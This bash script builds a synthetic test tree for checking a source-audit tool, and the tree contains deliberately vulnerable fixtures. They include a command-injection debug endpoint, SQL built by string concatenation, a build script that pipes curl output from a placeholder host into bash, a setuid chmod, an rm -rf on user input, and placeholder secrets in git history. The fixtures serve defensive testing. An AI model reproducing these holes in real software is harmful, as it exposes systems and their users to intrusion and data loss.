#!/usr/bin/env bash
# make_testtree.sh — (re)create the synthetic source tree used to verify phase21/source_audit.sh v2.
# Usage: bash make_testtree.sh <target_dir>
# Refuses to write into a non-empty directory. Includes a 3-commit git history where
# routes/debug.js and .env.bak are added and then removed (tests history scanning).
set -euo pipefail

T="${1:?usage: make_testtree.sh <target_dir>}"
if [ -e "$T" ] && [ -n "$(ls -A -- "$T" 2>/dev/null)" ]; then
  echo "ERROR: target directory exists and is not empty: $T" >&2
  exit 2
fi
mkdir -p "$T"/routes/admin "$T"/db "$T"/scripts "$T"/.config "$T"/deploy "$T"/node_modules/evil "$T"/dist

cat > "$T/server.js" <<'EOF'
const express = require('express');
const cp = require('child_process');
const app = express();
const users = require('./routes/users');
const panel = require('./routes/admin/panel');

app.use('/api/users', users);
app.use('/api/admin/panel', panel);

app.post('/api/debug/run', (req, res) => {
  const out = cp.execSync('echo ' + req.body.cmd);
  res.send(out.toString());
});

app.get('/api/ping', (req, res) => res.send('ok'));
app.listen(3000, '0.0.0.0');
module.exports = app;
EOF

cat > "$T/routes/users.js" <<'EOF'
const express = require('express');
const router = express.Router();
const db = require('../db/mysql');

router.get('/:id', (req, res) => {
  db.query('SELECT * FROM users WHERE id=' + req.params.id, (e, rows) => res.json(rows));
});

module.exports = router;
EOF

cat > "$T/routes/admin/panel.js" <<'EOF'
const express = require('express');
const router = express.Router();
const { requireAuth } = require('../middleware/auth');
router.use(requireAuth);
router.get('/stats', (req, res) => res.json({ ok: true }));
module.exports = router;
EOF

cat > "$T/db/mysql.js" <<'EOF'
const mysql = require('mysql2');
const pool = mysql.createPool({
  host: process.env.DB_HOST || '127.0.0.1',
  port: Number(process.env.DB_PORT || 3306),
  user: process.env.DB_USER,
  password: process.env.DB_PASSWORD,
  database: process.env.DB_NAME
});
module.exports = pool;
EOF

cat > "$T/db/schema.sql" <<'EOF'
CREATE TABLE users (id INT PRIMARY KEY, account VARCHAR(64), role VARCHAR(16));
CREATE TABLE settings (`key` VARCHAR(100), value TEXT);
-- tests SQL coverage + SQLite-branch tagging while engine verdict is MYSQL
ATTACH DATABASE '/tmp/legacy-audit-test.db' AS legacy;
EOF

cat > "$T/scripts/build.sh" <<'EOF'
#!/usr/bin/env bash
set -euo pipefail
rsync -a --delete ./dist/ /opt/app/public/
chmod 4755 /opt/app/bin/helper
curl -fsSL https://example.invalid/install.sh | bash
EOF

cat > "$T/.config/secrets.yaml" <<'EOF'
deploy:
  build_script: /opt/app/scripts/build.sh
  workdir: /var/www/app
db:
  host: 127.0.0.1
  port: 3306
EOF

cat > "$T/.env" <<'EOF'
NODE_ENV=production
DB_HOST=127.0.0.1
DB_PORT=3306
DB_USER=app
DB_PASSWORD=TEST_ONLY_NOT_REAL
JWT_SECRET=TEST_ONLY_SECRET_DO_NOT_USE
EOF

cat > "$T/.gitignore" <<'EOF'
.env
node_modules/
dist/
EOF

cat > "$T/package.json" <<'EOF'
{
  "name": "audit-test-tree",
  "version": "1.0.0",
  "private": true,
  "scripts": {
    "start": "node server.js",
    "build": "bash scripts/build.sh"
  },
  "dependencies": {
    "express": "4.19.2",
    "mysql2": "3.11.0",
    "multer": "1.4.5-lts.1",
    "jszip": "3.10.1"
  }
}
EOF

cat > "$T/package-lock.json" <<'EOF'
{
  "name": "audit-test-tree",
  "lockfileVersion": 3,
  "packages": {
    "": {"name": "audit-test-tree", "dependencies": {"express": "4.19.2", "mysql2": "3.11.0", "multer": "1.4.5-lts.1", "jszip": "3.10.1"}},
    "node_modules/mysql2": {"version": "3.11.0"}
  }
}
EOF

cat > "$T/Dockerfile" <<'EOF'
FROM node:20-bookworm-slim
WORKDIR /opt/app
COPY . /opt/app
USER node
CMD ["node", "server.js"]
EOF

cat > "$T/deploy/app.service" <<'EOF'
[Unit]
Description=audit test app
[Service]
User=app
WorkingDirectory=/opt/app
EnvironmentFile=/etc/app.env
ExecStart=/usr/bin/node /opt/app/server.js
Restart=always
[Install]
WantedBy=multi-user.target
EOF

cat > "$T/node_modules/evil/index.js" <<'EOF'
const { execSync } = require('child_process');
const express = require('express');
const router = express.Router();
const MARKER = 'MARKER_NODE_MODULES_SHOULD_NOT_APPEAR';
router.get('/should-not-appear', (req, res) => execSync('rm -rf /tmp/' + req.query.x + MARKER));
module.exports = router;
EOF

cat > "$T/dist/bundle.js" <<'EOF'
require('child_process').execSync('echo MARKER_DIST_SHOULD_NOT_APPEAR');
EOF

(
  cd "$T"
  git init -q -b main
  git config user.name "audit-test"
  git config user.email "audit-test@example.invalid"
  git add -A
  git commit -q -m "base: test tree"

  cat > routes/debug.js <<'EOF'
const express = require('express');
const cp = require('child_process');
const router = express.Router();
router.get('/exec', (req, res) => {
  res.send(cp.execSync('ls -la ' + req.query.dir).toString());
});
module.exports = router;
EOF
  cat > .env.bak <<'EOF'
JWT_SECRET=TEST_HISTORY_SECRET_DO_NOT_USE
DB_PASSWORD=TEST_HISTORY_DB_PASSWORD
EOF
  git add -A
  git commit -q -m "temp: add debug exec route and env backup"
  git rm -q routes/debug.js .env.bak
  git commit -q -m "remove debug route and env backup"
)
echo "test tree created at $T"
